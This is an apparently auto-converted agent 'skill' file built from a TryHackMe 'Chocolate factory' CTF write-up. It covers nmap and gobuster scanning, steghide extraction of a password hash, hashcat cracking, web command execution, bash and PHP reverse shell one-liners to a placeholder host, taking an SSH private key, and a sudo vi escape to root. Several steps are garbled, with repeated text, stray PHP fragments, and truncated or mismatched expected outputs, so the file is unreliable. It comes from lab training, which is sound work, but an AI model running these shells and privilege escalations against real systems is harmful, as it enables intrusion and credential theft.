---
id: challenge-chocolate-factory-f5c06f
name: Chocolate factory
description: I tend to start with an nmap scan, rustscan is a great "alternative" (it also uses nmap)
category: crypto
triggers: [chocolate factory, rsa, unknown, chocolate, factory]
tools: [nmap, gobuster, netcat, python, strings, file, steghide, hashcat]
artifacts: [.txt, .jpg]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: xnomas-tryhackme-writeups-ddb678534433
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Chocolate factory

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `xnomas-tryhackme-writeups-ddb678534433.json` (`TECH-A8CA936F7D082823`)
**Source validation:** `imported`

## When to use

- Chocolate factory
- rsa
- Unknown

## Steps

### 1. NMAP

nmap -sC -sV -vv -oN nmap.txt {target_ip} Let's break it down: sC starts nmap with default scripts, and yes! Nmap has an NSE scripting engine. Very cool sV makes nmap enumerate services for their versions vv sets the output to very verbose oN nmap.txt writes a log to nmap.txt Output: (this one will be massive) So yeah... alot of these are dead ends probably. So which returned fine?

**Expected:** 21/tcp open ftp syn-ack ttl 63 vsftpd 3.0.3 |_auth-owners: ERROR: Script execution failed (use -d to debug) | ftp-anon: Anonymous FTP login allowed (FTP code 230) |_-rw-rw-r-- 1 1000 1000 208838 Sep 30 14:31 gum_room.jpg | ftp-syst: | STAT: | FTP server status: | Connected to ::ffff:{target_ip} | Logged in as ftp | TYPE: ASCII | No session bandwidth limit | Session timeout in seconds is 300 | Control connection is plain text | Data connections will be plain text | At session startup, client coun

### 2. Steganography

Use steghide: cat b64.txt | base64 -d and that gives us a limited /etc/passwd output!

```bash
steghide --extract -sf gum_room.jpg
Enter passphrase:
wrote extracted data to "b64.txt".
```

**Expected:** charlie:$6$CZJnCPeQWp9/jpNx$khGlFdICJnr8R3JC/jTR2r7DrbFLp8zq8469d3c0.zuKN4se61FObwWGxcHZqO2RJHkkL1jjPYeeGyIJWE82X/:18535:0:99999:7:::

### 3. Hash cracking

I couldn't crack this in a reasonable time space, so if you don't have an OpenCL GPU try the web based method :)*

```bash
hashcat --force -a 0 -m 1800 hash /usr/share/wordlists/rockyou.txt
```

### 4. WEB

At the same time I looked at the website and ran gobuster:

**Expected:** $ ~/go/bin/gobuster dir -u http://$IP -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -t 20 -x php =============================================================== Gobuster v3.0.1 by OJ Reeves (@TheColonial) & Christian Mehlmauer (@_FireFart_) =============================================================== [+] Url: http://{target_ip} [+] Threads: 20 [+] Wordlist: /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt [+] Status codes: 200,204,301,302,307,401,403 [+] User Age

### 5. home.php

We have a online command line.... time to try some basic commands. Enter ls: Then the tricky one:

```bash
cat key_rev_key // and then Ctrl + U to view source
```

**Expected:** home.jpg home.php image.png index.html index.php.bak key_rev_key validate.php

### 6. home.php (command 2)

We have a online command line.... time to try some basic commands. Enter ls: Then the tricky one:

```bash
cat validate.php
```

**Expected:** home.jpg home.php image.png index.html index.php.bak key_rev_key validate.php

### 7. home.php (command 3)

We have a online command line.... time to try some basic commands. Enter ls: Then the tricky one:

```bash
window.location='home.php'";
	}
	else{
		echo "alert('Incorrect Credentials');";
		echo "window.location='index.html'";
	}
?>
```

**Expected:** home.jpg home.php image.png index.html index.php.bak key_rev_key validate.php

### 8. Reverse shell

Hey, since we have command execution, lets actually get on the machine: and start a netcat listener: nc -lvnp 8888. Perfect! We are www-data! Now ofcourse, you could have skipped the whole thing and go straight for reverse shell, but I like to play around :)

```bash
bash -i >& /dev/tcp/YOUR_VPN_IP/8888 0>&1
```

### 9. Reverse shell (command 2)

Hey, since we have command execution, lets actually get on the machine: and start a netcat listener: nc -lvnp 8888. Perfect! We are www-data! Now ofcourse, you could have skipped the whole thing and go straight for reverse shell, but I like to play around :)

```bash
php -r '$sock=fsockopen("YOUR_VPN_IP",8888);$proc=proc_open("/bin/sh -i", array(0=>$sock, 1=>$sock, 2=>$sock),$pipes);'
```

### 10. USER

So how do we get to charlie? We have a password, but nope, not right. Look into his /home/ directory. We cannot access the user.txt flag, but we can get the ssh private key. Get it back to your machine (I just used cat and literally copied the output to a file id_rsa) and then: And bang we are charlie! Get your flag and time to look at privesc.

```bash
chmod 600 id_rsa
ssh charlie@$IP -i id_rsa
```

**Expected:** output to a file id_rsa) and then: And bang we are charlie! Get your flag and time to look at privesc.

### 11. Privesc

Run id and we get the following output: Do the following:

```bash
charlie@chocolate-factory:/home/charlie$ sudo -l
Matching Defaults entries for charlie on chocolate-factory:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User charlie may run the following commands on chocolate-factory:
    (ALL : !root) NOPASSWD: /usr/bin/vi
```

**Expected:** charlie@chocolate-factory:/home/charlie$ id uid=1000(charlie) gid=1000(charley) groups=1000(charley),0(root),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd) ... $ sudo vi // press ESC and then type ':!/bin/bash -p'

### 12. root.py

Cool, we have a function, run it! python root.py

**Expected:** Enter the key:

## Placeholders to review

`YOUR_VPN_IP`, `ALL`, `NOPASSWD`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
